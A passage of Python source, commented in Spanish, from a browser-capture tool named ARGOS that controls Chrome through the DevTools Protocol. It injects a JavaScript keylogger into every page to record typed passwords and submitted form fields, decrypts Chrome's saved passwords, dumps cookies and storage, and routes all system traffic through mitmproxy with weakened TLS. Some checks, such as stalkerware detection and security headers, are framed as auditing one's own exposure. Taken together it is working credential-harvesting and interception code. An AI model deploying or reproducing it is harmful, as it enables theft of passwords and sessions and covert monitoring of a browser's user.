            for _ in range(20):
                _r = json.loads(_bws.recv())
                if _r.get("id") == 1:
                    break
            _bws.close()
            time.sleep(0.6)
            _resp = urllib.request.urlopen(f"http://127.0.0.1:{cdp_port}/json/list", timeout=3)
            tabs = [t for t in json.loads(_resp.read()) if t.get("type") == "page"]
        except Exception as _e:
            print(f"  {Y}No pude crear pestaña: {_e}{X}")
    if not tabs:
        print(f"  {R}No hay pestañas.{X}")
        # Cleanup: matar el Chrome que lanzamos para no dejar huerfano
        if chrome_pid:
            try:
                subprocess.run(["taskkill", "/F", "/T", "/PID", str(chrome_pid)],
                               capture_output=True, timeout=5)
            except Exception:
                pass
        return
    ws = ws_module.create_connection(tabs[0]["webSocketDebuggerUrl"])

    # ── 3. Activar dominios CDP ──
    ws.send(json.dumps({"id": 1, "method": "Network.enable", "params": {
        "maxTotalBufferSize": 1024 * 1024 * 1024,
        "maxResourceBufferSize": 100 * 1024 * 1024,
    }}))
    ws.send(json.dumps({"id": 2, "method": "Page.enable"}))
    ws.send(json.dumps({"id": 3, "method": "Runtime.enable"}))
    # ── 3a. Habilitar interceptación WebSocket ──
    ws.send(json.dumps({"id": 4, "method": "Network.enable", "params": {
        "maxTotalBufferSize": 1024 * 1024 * 1024,
        "maxResourceBufferSize": 100 * 1024 * 1024,
    }}))
    # ── 3b. Keylogger de formularios — inyección en cada documento nuevo ──
    ws.send(json.dumps({
        "id": 5,
        "method": "Page.addScriptToEvaluateOnNewDocument",
        "params": {"source": _KEYLOGGER_JS},
    }))
    # Inyectar también en la página actual (sin esperar navegación)
    ws.send(json.dumps({
        "id": 6,
        "method": "Runtime.evaluate",
        "params": {"expression": _KEYLOGGER_JS, "returnByValue": False},
    }))
    # ── 3b-bis. Shim de contadores de APIs sensibles (v3.2) — misma doble inyección
    ws.send(json.dumps({
        "id": 7,
        "method": "Page.addScriptToEvaluateOnNewDocument",
        "params": {"source": _API_SHIM_JS},
    }))
    ws.send(json.dumps({
        "id": 8,
        "method": "Runtime.evaluate",
        "params": {"expression": _API_SHIM_JS, "returnByValue": False},
    }))
    time.sleep(0.3)

    # ── 3c. Modo de inicio ──
    if clean_start:
        print(f"\n  {Y}Modo LIMPIO — perfil vacío, sin sesiones anteriores.{X}")
    else:
        print(f"\n  {GR}Modo estándar — conservando sesiones existentes (usa --clean para empezar limpio){X}")

    # ── 4. Extraer browser storage (PARTE CRÍTICA 4) ──
    print(f"\n  {C}Extrayendo cookies y storage del navegador...{X}")
    storage_findings, cmd_id[0] = extract_browser_storage(ws, cmd_id[0])
    if on_storage:
        try:
            on_storage(storage_findings or [])
        except Exception:
            pass

    # ── 4x. DevTools Expert — extracción profunda opcional ──
    # Activo con: --devtools, --hook-eval, --mobile, --deobfuscate
    _dt_session    = None
    _dt_results    = {}
    _hook_eval_id  = None
    _session_dir_val = None   # se resolverá más abajo cuando exista session_dir

    if (devtools_mode or hook_eval or mobile or deobfuscate) and not _DEVTOOLS_AVAILABLE:
        print(f"  {Y}[!] argos_devtools.py no encontrado — DevTools Expert no disponible{X}")
    elif devtools_mode or hook_eval or mobile or deobfuscate:
        print(f"\n  {B}{C}── DevTools Expert ──{X}")
        try:
            # Reutilizamos ws con un CDPSession que lo envuelve (sin cerrarlo)
            _dt_session = _DT_Session(ws)

            # Emulación de dispositivo (antes de navegar)
            if mobile:
                _dt_emulate_mobile(_dt_session, mobile)

            # Hook de eval() — persistente en futuras cargas de página
            if hook_eval:
                _hook_eval_id = _dt_hook_eval(_dt_session)

        except Exception as _dt_init_err:
            print(f"  {Y}[DT] Error de inicialización: {_dt_init_err}{X}")

    # ── 4a. Contraseñas guardadas de Chrome (Login Data SQLite + DPAPI/AES-GCM) ──
    print(f"\n  {C}Extrayendo contraseñas guardadas de Chrome...{X}")
    try:
        pw_findings = extract_chrome_passwords()
    except Exception as _pw_err:
        print(f"  {Y}[!] Error extrayendo contraseñas: {_pw_err}{X}")
        pw_findings = []
    if pw_findings:
        print(f"\n  {R}{B}[!] {len(pw_findings)} contraseñas guardadas en Chrome:{X}")
        for p in pw_findings[:5]:
            masked = ("*" * min(len(p["password"]), 4) + p["password"][4:8]) if p["password"] else ""
            print(f"  {R}  {p['url'][:60]:60s}  {p['username']:30s}  {masked}{X}")
        if len(pw_findings) > 5:
            print(f"  {R}  ... y {len(pw_findings)-5} más (ver report completo){X}")
    else:
        print(f"  {GR}  Sin contraseñas guardadas en Chrome.{X}")

    if storage_findings:
        print(f"\n  {B}═══ STORAGE DEL NAVEGADOR ═══{X}")
        own_count = sum(1 for s in storage_findings if s.get("severity") == "own_session")
        exposed_count = len(storage_findings) - own_count
        print(f"  Propias: {own_count} | Expuestas/peligrosas: {exposed_count}")
        for sf in storage_findings:
            col = R if sf["severity"] == "exposed" else (Y if sf["severity"] == "own_session" else G)
            print(f"  {col}• {sf['label']}{X}")
            if sf.get("flags"):
                for flag in sf["flags"]:
                    print(f"    {R}⚠ {flag}{X}")
            # ── Enviar storage findings al GUI (solo los relevantes) ──
            if on_finding and sf.get("severity") == "own_session":
                # Solo enviar SESIONES PROPIAS al GUI (las expuestas son ruido de storage viejo)
                on_finding({
                    "type":      sf.get("label", "Storage").replace("Cookie: ", "🍪 ").replace("TU sesión: ", "🔑 "),
                    "score":     4,
                    "severity":  "own_session",
                    "ownership": "own",
                    "value":     sf.get("label", ""),
                    "value_display": sf.get("label", ""),
                    "source":    "browser_storage",
                    "url":       sf.get("url", ""),
                    "url_display": (sf.get("url", "")[:100] + "…") if len(sf.get("url", "")) > 100 else sf.get("url", ""),
                    "timestamp": datetime.now().strftime("%H:%M:%S"),
                    "fp_suspect": True,
                })

    # ── Enviar contraseñas al GUI (solo las primeras 10, son propias) ──
    if pw_findings and on_finding:
        for p in pw_findings[:10]:
            on_finding({
                "type":      "🔑 Contraseña guardada",
                "score":     10,
                "severity":  "critical",
                "ownership": "own",
                "value":     f"{p.get('username','?')} @ {p.get('url','')}",
                "value_display": f"{p.get('username','?')} @ {p.get('url','')[:60]}{'…' if len(p.get('url','')) > 60 else ''}",
                "source":    "chrome_login_data",
                "url":       p.get("url", ""),
                "url_display": (p.get("url", "")[:100] + "…") if len(p.get("url", "")) > 100 else p.get("url", ""),
                "timestamp": datetime.now().strftime("%H:%M:%S"),
                "fp_suspect": True,  # Son propias, no del objetivo
            })

    # ── 4b. Proxy mode: lanzar mitmproxy ANTES de Page.navigate ──
    # La navegación del objetivo debe pasar por mitm. Antes esto iba tras
    # navigate (la página cargaba directa, sin capturar). Ahora mitm escucha
    # y el proxy del sistema está activo antes de navegar → Chrome enruta.
    if proxy_mode:
        if not MITMPROXY_AVAILABLE:
            print(f"  {R}[PROXY] mitmproxy no instalado — pip install mitmproxy{X}")
        else:
            # _pport ya reservado antes del Popen de Chrome (para --proxy-server)
            print(f"  {C}[PROXY] Verificando certificado CA...{X}")
            if _ensure_mitmproxy_cert():
                _proxy_queue = ARGOS_DIR / "proxy_queue.jsonl"
                _proxy_queue.write_text("", encoding="utf-8")
                _addon_path = ARGOS_DIR / "_proxy_addon.py"
                _write_proxy_addon(_addon_path, _proxy_queue, domain_filter or "")
                if _set_system_proxy(_pport):
                    import atexit
                    atexit.register(_restore_system_proxy)
                    _proxy_proc = subprocess.Popen(
                        [_MITMDUMP_BIN, "-s", str(_addon_path),
                         "--listen-host", "127.0.0.1",
                         "--listen-port", str(_pport),
                         # ssl_insecure: evita "hostname mismatch" en redirects http->https
                         # http2=false: IIS 8.5 y similares no soportan HTTP/2
                         # ciphers_server SECLEVEL=1: permite DH keys pequeñas (512/1024 bit)
                         # que usan servidores IIS/Apache viejos (error "dh key too small")
                         "--set", "ssl_insecure=true",
                         "--set", "http2=false",
                         "--set", "ciphers_server=DEFAULT@SECLEVEL=1",
                         "-q"],
                        stdout=subprocess.DEVNULL, stderr=subprocess.PIPE
                    )
                    # ── Verificar que mitmdump arrancó de verdad ──
                    time.sleep(2.0)
                    if _proxy_proc.poll() is not None:
                        # mitmdump crasheó antes de escuchar
                        _proxy_err = _proxy_proc.stderr.read().decode("utf-8", errors="replace")[:500]
                        print(f"  {R}[PROXY] mitmdump crasheó al arrancar (exit {_proxy_proc.returncode}){X}")
                        print(f"  {R}[PROXY] Error: {_proxy_err[:300]}{X}")
                        _restore_system_proxy()
                        _proxy_proc = None
                    else:
                        # Verificar que el puerto está abierto
                        _port_ok = False
                        for _ in range(10):
                            try:
                                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as _ts:
                                    _ts.settimeout(1)
                                    _ts.connect(("127.0.0.1", _pport))
                                    _port_ok = True
                                    break
                            except (OSError, socket.timeout):
                                time.sleep(0.5)
                        if not _port_ok:
                            print(f"  {R}[PROXY] mitmdump arrancó pero no escucha en el puerto {_pport}{X}")
                            _proxy_proc.terminate()
                            _restore_system_proxy()
                            _proxy_proc = None
                        else:
                            print(f"  {G}[PROXY] mitmproxy activo en 127.0.0.1:{_pport}{X}")
                            print(f"  {GR}[PROXY] Capturando tráfico de TODO el sistema (Discord, Teams, apps nativas...){X}")
                else:
                    print(f"  {R}[PROXY] Error configurando proxy del sistema{X}")
            else:
                print(f"  {R}[PROXY] Error instalando certificado CA de mitmproxy{X}")

    # Traer la pestaña al frente para que el usuario vea cual es la ventana de ARGOS
    try:
        ws.send(json.dumps({"id": 9, "method": "Page.bringToFront"}))
    except Exception:
        pass

    if target_url:
        ws.send(json.dumps({"id": 10, "method": "Page.navigate", "params": {"url": target_url}}))
        print(f"  Navegando a {target_url}")
    else:
        # Sin URL: pagina de aterrizaje para que quede claro cual es la ventana de
        # ARGOS y que hay que navegar desde aqui. (about:blank confunde.)
        _landing = ("data:text/html;charset=utf-8," + _urlquote(
            "<!doctype html><html><head><meta charset='utf-8'><title>ARGOS</title>"
            "<style>body{font-family:system-ui,sans-serif;background:#0f1115;color:#e6e6e6;"
            "margin:0;height:100vh;display:flex;align-items:center;justify-content:center}"
            ".box{border:1px solid #2a3340;border-radius:12px;padding:28px 36px;max-width:640px;"
            "text-align:center}h1{color:#7fd1ff;margin:0 0 8px}p{color:#b8b8b8;line-height:1.55}"
            "code{background:#1a1f29;padding:2px 6px;border-radius:4px;color:#ffc850}</style></head>"
            "<body><div class='box'><h1>\U0001F441 ARGOS — ventana de captura</h1>"
            "<p>Esta es la ventana que ARGOS esta vigilando. Escribe una URL en la barra de "
            "direcciones de arriba y navega con normalidad.</p>"
            "<p>Todo lo que cargue se captura en vivo en ARGOS Eye (pestañas "
            "<code>Hallazgos</code> y <code>Cookies / Storage</code>).</p>"
            "<p>Para el informe, pulsa <code>■ Detener</code> en ARGOS Eye "
            "(no cierres esta ventana).</p></div></body></html>"))
        ws.send(json.dumps({"id": 10, "method": "Page.navigate", "params": {"url": _landing}}))
        print(f"  {Y}Ventana ARGOS lista — escribe tu URL en la barra de Chrome y navega.{X}")

    print(f"\n  {Y}Escaneando. Navega en Chrome. Ctrl+C para parar y guardar.{X}")
    if proxy_mode and _proxy_proc:
        print(f"  {C}[PROXY activo] También capturando tráfico de apps fuera de Chrome.{X}")
    print(f"  {GR}Legenda: [PROPIA] = tu sesión | [EXPUESTA] = datos del objetivo{X}\n")

    # ── 5. Bucle de captura ──
    def get_body(req_id, timeout=3):
        cmd_id[0] += 1
        cid = cmd_id[0]
        ws.send(json.dumps({"id": cid, "method": "Network.getResponseBody", "params": {"requestId": req_id}}))
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                ws.settimeout(timeout)
                raw = ws.recv()
                msg = json.loads(raw)
                if msg.get("id") == cid:
                    res = msg.get("result", {})
                    if res.get("base64Encoded"):
                        return ""
                    return res.get("body", "")
            except ws_module.WebSocketTimeoutException:
                continue
            except Exception:
                break
        return ""

    def handle_event(msg):
        method = msg.get("method", "")
        params = msg.get("params", {})

        if method == "Network.requestWillBeSent":
            url = params.get("request", {}).get("url", "")
            req_id = params.get("requestId", "")
            # Inventarios ANTES del filtro: el mapa de terceros necesita ver
            # también lo que el filtro de dominio descartaría (trackers, CDN).
            req = params.get("request", {})
            headers = req.get("headers", {})
            post_data = req.get("postData", "")
            _inv_record_request(url, headers, post_data, domain_filter or "")
            # Cola del Repeater: se graba ANTES del filtro (el material crudo
            # vale más que el filtrado) — la grabadora salta el ruido estático.
            argos_repeater.record_request(req.get("method", "GET"), url, headers, post_data)
            if is_noise(url) or (domain_filter and domain_filter.lower() not in url.lower()):
                return

            # ── Detección de stalkerware ──
            sw_alert = check_stalkerware(url)
            if sw_alert:
                add_finding(sw_alert)
                col = R + B
                print(f"\n{col}[10/10] STALKERWARE DETECTADO — {sw_alert['stalkerware_domain']}{X}")
                print(f"  {R}URL: {url[:100]}{X}")
                print(f"  {Y}→ App de vigilancia comercial — rastreo sin consentimiento{X}")

            for h, v in headers.items():
                hl = h.lower()
                if hl in ("cookie", "authorization", "x-auth-token", "x-api-key",
                           "x-access-token", "x-session-token", "x-csrf-token"):
                    scan(f"{h}: {v}", f"REQ header [{h}]", url, is_response=False)

            if post_data:
                scan(post_data, "POST body", url, is_response=False)

            if "?" in url:
                qs = url.split("?", 1)[1]
                scan(qs, "URL params", url, is_response=False)

            pending[req_id] = url

        elif method == "Network.responseReceived":
            req_id = params.get("requestId", "")
            resp = params.get("response", {})
            url = resp.get("url", pending.get(req_id, ""))
            status = resp.get("status", 0)
            resp_headers = resp.get("headers", {})
            ct = (resp_headers.get("content-type", "") or resp_headers.get("Content-Type", "") or "").lower()

            # Inventarios ANTES del filtro (mapa de terceros + matriz cabeceras
            # + errores), igual que en requestWillBeSent.
            _inv_record_response(url, resp_headers, status, ct, domain_filter or "")

            if is_noise(url) or (domain_filter and domain_filter.lower() not in url.lower()):
                if req_id in pending:
                    del pending[req_id]
                return

            # Capturar content-type (para filtrar FPs en body y auditar headers solo en HTML)

            # ── Analizar headers de seguridad (PARTE CRÍTICA 3) — una vez por dominio ──
            # Solo auditar en respuestas HTML — JS/CSS/imágenes no tienen sentido para headers de seguridad
            if status == 200 and url.startswith("http") and ("text/html" in ct or not ct):
                url_domain = urlparse(url).netloc.lower()
                if url_domain and url_domain not in seen_sec_domains:
                    seen_sec_domains.add(url_domain)
                    sec = analyze_security_headers(resp_headers, url)
                    if sec:
                        security_findings.extend(sec)
                        for s in sec:
                            col = _col_severity(s["severity"])
                            print(f"  {col}🔒 {s['label']} — {url[:60]}{X}")
                            print(f"    {Y}→ {s['why']}{X}")
                            # ── Enviar security findings al GUI ──
                            if on_finding:
                                on_finding({
                                    "type":      s.get("label", "Security header"),
                                    "score":     7 if s.get("severity") == "high" else 5,
                                    "severity":  s.get("severity", "medium"),
                                    "ownership": "exposed",
                                    "value":     s.get("why", "")[:60],
                                    "source":    "security_headers",
                                    "url":       url[:150],
                                    "timestamp": datetime.now().strftime("%H:%M:%S"),
                                })

            # Headers sensibles en respuesta
            for h, v in resp_headers.items():
                if h.lower() in ("set-cookie", "x-auth-token", "x-access-token"):
                    scan(f"{h}: {v}", f"RESP header [{h}]", url, is_response=True)
                    if h.lower() == "set-cookie":
                        # v3.2 — vida de la sesión: Expires/Max-Age de cada cookie
                        # (la métrica de "cuánto vale robar esta sesión")
                        try:
                            _record_cookie_lifetime(url, v)
                        except Exception:
                            pass

            if req_id:
                resp_ct[req_id] = ct

            if req_id in pending:
                if status == 200:
                    body_q.append({"req_id": req_id, "url": url, "content_type": ct})
                # v3.2: bodies de error también se leen — los 4xx/5xx llevan
                # stack traces, rutas internas y SQL verbose que el motor
                # escanea como cualquier otro body. Cota 50 por sesión: un site
                # torrencial de 404s no debe atascar el bucle (cada fetch es
                # un roundtrip CDP).
                elif 400 <= status < 600 and _ERR_BODY_FETCHED[0] < 50:
                    _ERR_BODY_FETCHED[0] += 1
                    body_q.append({"req_id": req_id, "url": url, "content_type": ct})

            if req_id in pending:
                del pending[req_id]

        elif method == "Network.webSocketCreated":
            ws_url = params.get("url", "")
            req_id = params.get("requestId", "")
            col = C
            print(f"\n  {col}⚡ WebSocket abierto: {ws_url[:80]}{X}")
            # Registrar URL del WebSocket para frames posteriores
            if req_id and ws_url:
                pending_ws[req_id] = ws_url
            # Escanear la URL del WebSocket
            scan(ws_url, "WS connect", ws_url, is_response=False)

        elif method == "Network.webSocketFrameSent":
            # Frame enviado por el navegador (cliente → servidor)
            req_id = params.get("requestId", "")
            resp = params.get("response", {})
            payload_data = resp.get("payloadData", "") if resp else params.get("data", "")
            if payload_data and len(payload_data) > 5:
                # Obtener URL del WebSocket si está en pending_ws
                ws_url = pending_ws.get(req_id, "websocket")
                scan(payload_data, f"WS send", ws_url, is_response=False)

        elif method == "Network.webSocketFrameReceived":
            # Frame recibido del servidor (servidor → cliente)
            req_id = params.get("requestId", "")
            resp = params.get("response", {})
            payload_data = resp.get("payloadData", "") if resp else params.get("data", "")
            if payload_data and len(payload_data) > 5:
                ws_url = pending_ws.get(req_id, "websocket")
                scan(payload_data, f"WS recv", ws_url, is_response=True)

        elif method == "Network.webSocketClosed":
            req_id = params.get("requestId", "")
            if req_id in pending_ws:
                del pending_ws[req_id]

        elif method == "Network.webSocketWillSendHandshakeRequest":
            req_id = params.get("requestId", "")
            ws_req = params.get("request", {})
            ws_url = ws_req.get("url", pending_ws.get(req_id, ""))
            headers = ws_req.get("headers", {})
            if req_id and ws_url:
                pending_ws[req_id] = ws_url
            for h, v in headers.items():
                hl = h.lower()
                if hl in ("cookie", "authorization", "sec-websocket-protocol",
                           "x-auth-token", "x-api-key", "x-session-token"):
                    scan(f"{h}: {v}", f"WS handshake [{h}]", ws_url, is_response=False)

        elif method == "Runtime.consoleAPICalled":
            # Keylogger — captura console.log con prefijo [ARGOS_KL]
            for arg in params.get("args", []):
                raw = arg.get("value", "")
                if not isinstance(raw, str) or not raw.startswith("[ARGOS_KL]"):
                    continue
                try:
                    kl = json.loads(raw[10:])
                    page_url = kl.get("url", "")
                    if kl.get("type") == "field":
                        field_name = kl.get("field", "password")
                        val        = kl.get("value", "")
                        if val:
                            add_finding({
                                "type":      "Contraseña capturada (pre-submit)",
                                "score":     9,
                                "severity":  "critical",
                                "ownership": "own",
                                "value":     f"{field_name} = {val}",
                                "value_display": f"{field_name} = {val[:60]}{'…' if len(val) > 60 else ''}",
                                "source":    "KEYLOGGER field",
                                "url":       page_url,
                                "url_display": page_url[:100] + ("…" if len(page_url) > 100 else ""),
                                "timestamp": datetime.now().strftime("%H:%M:%S"),
                                "explain":   "Contraseña tecleada capturada ANTES de pulsar Enviar.",
                            })
                            print(f"\n{R}{B}[KL] Campo contraseña capturado:{X} {field_name} = {val[:30]}...")
                            print(f"  {GR}URL: {page_url[:80]}{X}")
                    elif kl.get("type") == "submit":
                        form_data = kl.get("data", {})
                        for field, val in form_data.items():
                            is_pw = "pass" in field.lower() or "pwd" in field.lower() or "contrase" in field.lower()
                            add_finding({
                                "type":      "Campo de formulario (submit)",
                                "score":     9 if is_pw else 5,
                                "severity":  "critical" if is_pw else "medium",
                                "ownership": "own",
                                "value":     f"{field} = {val}",
                                "value_display": f"{field} = {val[:60]}{'…' if len(val) > 60 else ''}",
                                "source":    "KEYLOGGER submit",
                                "url":       page_url,
                                "url_display": page_url[:100] + ("…" if len(page_url) > 100 else ""),
                                "timestamp": datetime.now().strftime("%H:%M:%S"),
                                "explain":   "Dato de formulario capturado en el momento del submit.",
                            })
                        if form_data:
                            print(f"\n{R}{B}[KL] Submit capturado:{X} {len(form_data)} campos")
                            print(f"  {GR}URL: {page_url[:80]}{X}")
                except Exception:
                    pass

    last_save      = time.time()
    _chrome_closed = False

    def _reconnect_ws():
        """Si la pestaña conectada se cae (el sitio abre popups y la cierra,
        o la cierras tú, o el renderer crashea), reconectar a otra pestaña viva
        del mismo Chrome para no perder toda la captura. Devuelve el ws nuevo,
        o False si no quedan pestañas."""
        try:
            _r = urllib.request.urlopen(f"http://127.0.0.1:{cdp_port}/json/list", timeout=3)
            _tabs = [t for t in json.loads(_r.read()) if t.get("type") == "page"]
            if not _tabs:
                return False
            _ws_new = ws_module.create_connection(_tabs[0]["webSocketDebuggerUrl"])
            # Re-activar dominios CDP en la nueva pestaña + keylogger
            _ws_new.send(json.dumps({"id": 1, "method": "Network.enable", "params": {
                "maxTotalBufferSize": 1024 * 1024 * 1024,
                "maxResourceBufferSize": 100 * 1024 * 1024,
            }}))
            _ws_new.send(json.dumps({"id": 2, "method": "Page.enable"}))
            _ws_new.send(json.dumps({"id": 3, "method": "Runtime.enable"}))
            _ws_new.send(json.dumps({"id": 5, "method": "Page.addScriptToEvaluateOnNewDocument",
                                      "params": {"source": _KEYLOGGER_JS}}))
            _ws_new.send(json.dumps({"id": 7, "method": "Page.addScriptToEvaluateOnNewDocument",
                                      "params": {"source": _API_SHIM_JS}}))
            # el documento ya cargado de la pestaña nueva no vio el shim → evaluate directo
            # (el IIFE tiene guard: si ya existe __ARGOS_API_CALLS, no-op)
            _ws_new.send(json.dumps({"id": 8, "method": "Runtime.evaluate",
                                     "params": {"expression": _API_SHIM_JS, "returnByValue": False}}))
            return _ws_new
        except Exception:
            return False

    try:
        while not stop_flag[0]:
            try:
                ws.settimeout(0.3)
                raw = ws.recv()
                if raw:
                    handle_event(json.loads(raw))
            except ws_module.WebSocketTimeoutException:
                pass
            except (ws_module.WebSocketConnectionClosedException, OSError):
                # La pestaña conectada se cayó (el sitio abrió popups y cerró
                # la pestaña original, la cerraste tú, o el renderer crasheó).
                # Reconectar a otra pestaña viva en vez de matar toda la sesión.
                _ws_new = _reconnect_ws()
                if _ws_new:
                    try:
                        ws.close()
                    except Exception:
                        pass
                    ws = _ws_new
                    print(f"  {Y}[CDP] Pestaña cerrada — reconectado a otra viva. Sigue navegando.{X}")
                    continue
                print(f"  {Y}[CDP] Conexión Chrome cerrada y no quedan pestañas — guardando y parando.{X}")
                _chrome_closed = True
                break
            except Exception:
                pass

            while body_q:
                item = body_q.pop(0)
                try:
                    body = get_body(item["req_id"])
                    if body:
                        ct = item.get("content_type", "")
                        scan(body, "RESP body", item["url"], is_response=True, content_type=ct)
                        # v3.2 — URLs hardcodeadas en el JS/bodies del site
                        try:
                            _record_js_urls(item["url"], body, ct)
                        except Exception:
                            pass
                        parse_dating_response(item["url"], body, dating_profiles, on_finding=on_finding)
                except Exception:
                    pass

            # ── Leer cola del proxy (si proxy_mode activo) ──
            if _proxy_queue and _proxy_queue.exists():
                try:
                    with open(_proxy_queue, "r", encoding="utf-8") as pf:
                        pf.seek(_proxy_offset)
                        for line in pf:
                            line = line.strip()
                            if not line:
                                continue
                            try:
                                entry = json.loads(line)
                                scan(entry["text"], entry["source"],
                                     entry["url"], is_response=entry.get("is_response", False),
                                     content_type=entry.get("content_type", ""))
                            except Exception:
                                pass
                        _proxy_offset = pf.tell()
                except Exception:
                    pass

            if time.time() - last_save > 30:
                # ── Verificar que mitmdump sigue vivo ──
                if _proxy_proc and _proxy_proc.poll() is not None:
                    print(f"  {R}[PROXY] mitmdump se murió (exit {_proxy_proc.returncode}) — restaurando proxy{X}")
                    _restore_system_proxy()
                    _proxy_proc = None
                try:
                    save_all(findings, security_findings, storage_findings, dating_profiles, pw_findings,
                             target_label=domain_filter)
                except Exception as _e:
                    print(f"  {R}[!] Error en guardado periódico: {_e}{X}")
                last_save = time.time()

    except KeyboardInterrupt:
        print(f"\n\n  Parando ARGOS...")
    except Exception as _loop_err:
        print(f"\n  {R}[ERROR] ARGOS terminó inesperadamente: {_loop_err}{X}")
        if on_finding:
            on_finding({"type": "_error", "_msg": str(_loop_err)})
        raise

    if _chrome_closed and on_finding:
        on_finding({"type": "_chrome_closed", "_msg": "Chrome cerró la conexión CDP"})

    # ── 7. Sondas del entorno de la página (v3.2 sección C) ──
    # Permisos concedidos al objetivo, service workers, iframes cross-origin y
    # leak WebRTC/STUN. 10s máximo (el STUN espera ~3s internamente). Solo
    # lecturas — no toca el navegador. Si la página está cerrada/muerta,
    # _probe_page_env devuelve error y no añade nada.
    try:
        _env = _probe_page_env(ws)
        if _env and "_error" not in _env:
            _PAGE_ENV.clear()
            _PAGE_ENV.update(_env)
            _n_probe = 0
            # Permisos sensibles CONCEDIDOS al objetivo = dato real de exposición
            for p in _env.get("permissions", []):
                if p.get("state") == "granted" and p.get("name") in ("geolocation", "camera", "microphone"):
                    add_finding({
                        "type":      f"Permiso concedido: {p.get('name')}",
                        "score":     6,
                        "severity":  "medium",
                        "ownership": "own",
                        "value":     p.get("name", ""),
                        "value_display": f"El objetivo tiene permiso de {p.get('name')} CONCEDIDO en este navegador",
                        "source":    "page_probe",
                        "url":       target_url or "",
                        "url_display": (target_url or "")[:100],
                        "timestamp": datetime.now().strftime("%H:%M:%S"),
                        "explain":   "El site puede usar el sensor sin volver a preguntar: geolocalización = posición en vivo disponible.",
                    })
                    _n_probe += 1
            # WebRTC: srflx = IP pública REAL (STUN va por UDP, fuera del proxy HTTP)
            def _es_publica(ip):
                _p = ip.split(".")
                if len(_p) != 4:
                    return True
                a, b = int(_p[0]), int(_p[1])
                return not (a in (10, 127) or (a == 172 and 16 <= b <= 31) or
                            (a == 192 and b == 168) or (a == 169 and b == 254))
            _wr = _env.get("webrtc") or []
            for ip in _wr:
                is_public = _es_publica(ip)
                add_finding({
                    "type":      "WebRTC IP leak",
                    "score":     6 if is_public else 3,
                    "severity":  "medium" if is_public else "low",
                    "ownership": "own",
                    "value":     ip,
                    "value_display": f"{'pública' if is_public else 'local'}: {ip}",
                    "source":    "page_probe (STUN)",
                    "url":       target_url or "",
                    "url_display": (target_url or "")[:100],
                    "timestamp": datetime.now().strftime("%H:%M:%S"),
                    "explain":   "Cualquier JS del objetivo obtiene esta IP sin permiso. Con proxy HTTP activo el STUN lo salta por UDP — la IP real queda expuesta aunque el tráfico pase por el proxy.",
                })
                _n_probe += 1
            if _n_probe:
                print(f"  {C}[PROBE] {_n_probe} hallazgo(s) de entorno de página (permisos/WebRTC){X}")
            _sws = _env.get("service_workers") or []
            _ifs = _env.get("iframes") or []
            if _sws or _ifs:
                print(f"  {C}[PROBE] {_sws and len(_sws) or 0} service worker(s), {_ifs and len(_ifs) or 0} iframe(s) → page_env.txt{X}")
        else:
            _err = (_env or {}).get("_error", "sin respuesta")
            print(f"  {Y}[PROBE] Sonda de entorno sin datos ({_err}) — normal si la pestaña cerró{X}")
    except Exception as _probe_err:
        print(f"  {Y}[PROBE] Error en sonda de entorno: {_probe_err}{X}")

    # ── 7b. Contadores de APIs sensibles (v3.2 — shim) ──
    # Lee window.__ARGOS_API_CALLS poblado durante TODA la sesión por _API_SHIM_JS.
    # Geolocalización/portapapeles/cámara usados por el objetivo = hallazgo directo.
    try:
        _probe_api_calls(ws, add_finding, target_url)
    except Exception as _api_err:
        print(f"  {Y}[APIS] Error leyendo contadores: {_api_err}{X}")

    _session_dir = None
    try:
        _session_dir = save_all(findings, security_findings, storage_findings, dating_profiles, pw_findings,
                                 target_label=domain_filter)
    except Exception as _e:
        print(f"  {R}[!] Error en guardado final: {_e}{X}")

    # ── DevTools Expert: extracción completa al final de la sesión ──
    # Va aquí (en run_argos) porque necesita _dt_session, hook_eval, deobfuscate,
    # target_url (locals/params de run_argos) + session_dir (devuelto por save_all).
    # Antes esto estaba dentro de save_all (módulo) y crasheaba por scope
    # (NameError _dt_session). Ahora sí corre cuando hay sesión DevTools activa.
    if _session_dir is not None and _dt_session is not None and _DEVTOOLS_AVAILABLE:
        try:
            _origin = ""
            if target_url:
                _p = urlparse(target_url)
                _origin = f"{_p.scheme}://{_p.netloc}"
            _dt_results = _dt_extract_full(
                _dt_session, output_dir=_session_dir, origin=_origin, url=target_url,
            )
            _dt_sensitive = _dt_results.get("sensitive_findings", [])
            if _dt_sensitive:
                print(f"\n  {R}{B}[DT] {len(_dt_sensitive)} hallazgos sensibles de DevTools{X}")
                for _s in _dt_sensitive[:5]:
                    print(f"    {R}• {_s.get('label','?')}{X}")
                # Entrar en `findings` para que salgan en findings.json,
                # report.txt y verdict.txt (antes solo vivían en
                # devtools/sensitive_findings.json, fuera de todo informe).
                for _s in _dt_sensitive:
                    add_finding({
                        "type":          _s.get("label", "Cookie/Storage sensible"),
                        "score":         7,
                        "severity":      _s.get("severity", "high"),
                        "ownership":     classify_finding(target_url or "", "devtools_extract", True),
                        "value":         _s.get("value", ""),
                        "value_display": _s.get("value_preview", str(_s.get("value", "")))[:120],
                        "source":        "DEVTOOLS cookie/storage",
                        "url":           target_url or "",
                        "url_display":   (target_url or "")[:100],
                        "timestamp":     datetime.now().strftime("%H:%M:%S"),
                        "explain":       "; ".join(_s.get("flags", [])),
                    })
                if on_finding:
                    for _s in _dt_sensitive:
                        on_finding({
                            "type":         "DT " + _s.get("label", "sensitive"),
                            "score":        7,
                            "severity":     _s.get("severity", "high"),
                            "ownership":    "exposed",
                            "value":        _s.get("value_preview", _s.get("value", ""))[:120],
                            "value_display": _s.get("label", ""),
                            "source":       "devtools_extract",
                            "url":          target_url or "",
                            "url_display":  (target_url or "")[:100],
                            "timestamp":    datetime.now().strftime("%H:%M:%S"),
                        })
            if hook_eval:
                _captures = _dt_read_eval(_dt_session)
                if _captures:
                    _cap_path = _session_dir / "devtools" / "eval_captures.json"
                    _cap_path.parent.mkdir(parents=True, exist_ok=True)
                    _cap_path.write_text(json.dumps(_captures, indent=2), encoding="utf-8")
                    print(f"  {Y}[DT] eval() capturó {len(_captures)} bloques → {_cap_path}{X}")
            if deobfuscate:
                _src_dir = _session_dir / "devtools" / "source_files"
                if _src_dir.exists():
                    _js_files = list(_src_dir.glob("*.js"))
                    print(f"\n  {C}[DT] Deofuscando {len(_js_files)} archivos JS...{X}")
                    for _jf in _js_files:
                        try:
                            _dt_deobf_file(str(_jf))
                        except Exception as _e:
                            print(f"  {Y}  Error en {_jf.name}: {_e}{X}")

            # ── Motor de detectores sobre los artefactos DevTools ──
